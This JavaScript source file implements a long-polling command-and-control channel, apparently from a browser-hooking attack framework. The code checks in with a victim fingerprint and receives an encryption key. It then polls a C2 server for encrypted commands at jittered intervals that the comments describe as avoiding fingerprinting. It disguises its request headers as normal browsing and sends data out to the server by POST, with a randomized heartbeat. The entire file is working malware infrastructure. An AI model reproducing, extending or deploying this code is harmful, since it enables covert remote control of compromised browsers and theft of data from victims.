/**
 * xhr_poll.js - Long-polling C2 channel via fetch.
 * Poll: GET /api/hook/poll/{session_id} for incoming messages.
 * Send: POST /api/hook/msg for outgoing data.
 * Jittered polling interval to avoid fingerprinting.
 * Inherits AES-GCM encryption from Channel base.
 */

class XHRChannel extends Channel {
  constructor(c2Base, fingerprint, opts = {}) {
    super(opts);
    this._c2Base = c2Base.replace(/\/+$/, '');
    this._fingerprint = fingerprint;
    this._pollTimer = null;
    this._polling = false;
    this._intentionalClose = false;
    this._heartbeatId = null;

    // Polling interval bounds (ms)
    this._pollMin = opts.pollMin || 3000;
    this._pollMax = opts.pollMax || 15000;

    // Backoff on errors
    this._errorCount = 0;
    this._maxErrorBackoff = 120000;
  }

  async connect() {
    this._intentionalClose = false;
    this._errorCount = 0;
    await this._checkin();
    this._connected = true;
    this._startPolling();
    this._startHeartbeat();
    this._flushQueue();
  }

  /**
   * Checkin to receive session id and encryption key.
   */
  async _checkin() {
    const resp = await fetch(this._c2Base + '/api/hook/msg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        type: 'checkin',
        data: { fingerprint: this._fingerprint }
      })
    });

    if (!resp.ok) throw new Error('Poll checkin failed: ' + resp.status);

    const msg = await resp.json();
    if (msg.type === 'config' && msg.key) {
      const keyBytes = Uint8Array.from(atob(msg.key), c => c.charCodeAt(0));
      await this._importKey(keyBytes);
      this._sessionId = msg.sid || null;
      if (msg.config) this._dispatch({ type: 'config', data: msg.config });
    }
  }

  /**
   * Start the jittered poll loop.
   */
  _startPolling() {
    if (this._polling) return;
    this._polling = true;
    this._schedulePoll();
  }

  _stopPolling() {
    this._polling = false;
    if (this._pollTimer) {
      clearTimeout(this._pollTimer);
      this._pollTimer = null;
    }
  }

  _schedulePoll() {
    if (!this._polling || this._intentionalClose) return;

    // Exponential backoff on consecutive errors
    let baseMin = this._pollMin;
    let baseMax = this._pollMax;
    if (this._errorCount > 0) {
      const backoff = Math.min(
        Math.pow(2, this._errorCount) * 1000,
        this._maxErrorBackoff
      );
      baseMin = Math.min(backoff, this._maxErrorBackoff);
      baseMax = Math.min(backoff * 1.5, this._maxErrorBackoff);
    }

    const delay = baseMin + Math.floor(Math.random() * (baseMax - baseMin));
    this._pollTimer = setTimeout(() => this._doPoll(), delay);
  }

  async _doPoll() {
    if (!this._polling || this._intentionalClose) return;

    try {
      const resp = await fetch(this._c2Base + '/api/hook/poll', {
        method: 'GET',
        headers: { 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'X-Sid': this._sessionId }
      });

      if (!resp.ok) {
        this._errorCount++;
        this._schedulePoll();
        return;
      }

      this._errorCount = 0;
      const contentType = resp.headers.get('content-type') || '';

      if (contentType.includes('application/json')) {
        const body = await resp.json();
        // C2 may return a batch of messages
        const messages = Array.isArray(body) ? body : (body.messages || [body]);
        for (const msg of messages) {
          if (msg && msg.type) {
            // Encrypted messages arrive base64-encoded
            if (msg.enc && msg.payload) {
              const raw = Uint8Array.from(atob(msg.payload), c => c.charCodeAt(0));
              const parsed = await this._parsePayload(raw);
              this._dispatch(parsed);
            } else {
              this._dispatch(msg);
            }
          }
        }
      }

      this._schedulePoll();
    } catch (_) {
      this._errorCount++;
      if (this._errorCount > 10) {
        this._connected = false;
      }
      this._schedulePoll();
    }
  }

  /**
   * Send data to C2 via POST.
   */
  async _transmit(payload) {
    const body = payload instanceof ArrayBuffer || payload instanceof Uint8Array
      ? this._toBase64(payload)
      : payload;

    const resp = await fetch(this._c2Base + '/api/hook/msg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        sid: this._sessionId,
        enc: payload instanceof ArrayBuffer || payload instanceof Uint8Array,
        payload: body
      })
    });

    if (!resp.ok) throw new Error('Poll send failed: ' + resp.status);
  }

  _toBase64(data) {
    const bytes = data instanceof Uint8Array ? data : new Uint8Array(data);
    let binary = '';
    for (let i = 0; i < bytes.length; i++) {
      binary += String.fromCharCode(bytes[i]);
    }
    return btoa(binary);
  }

  _startHeartbeat() {
    this._stopHeartbeat();
    const tick = () => {
      if (!this._connected) return;
      this._sendHeartbeat();
      const delay = 30000 + Math.floor(Math.random() * 90000);
      this._heartbeatId = setTimeout(tick, delay);
    };
    const initial = 30000 + Math.floor(Math.random() * 90000);
    this._heartbeatId = setTimeout(tick, initial);
  }

  async _sendHeartbeat() {
    try {
      await this.send({
        type: 'heartbeat',
        sid: this._sessionId,
        data: { ts: Date.now() }
      });
    } catch (_) {}
  }

  _stopHeartbeat() {
    if (this._heartbeatId !== null) {
      clearTimeout(this._heartbeatId);
      this._heartbeatId = null;
    }
  }

  disconnect() {
    this._intentionalClose = true;
    this._stopPolling();
    this._stopHeartbeat();
    super.disconnect();
  }

  clearSensitiveData() {
    this._encKey = null;
    this._sessionId = null;
    this._queue.length = 0;
    this._errorCount = 0;
  }
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = XHRChannel;
}
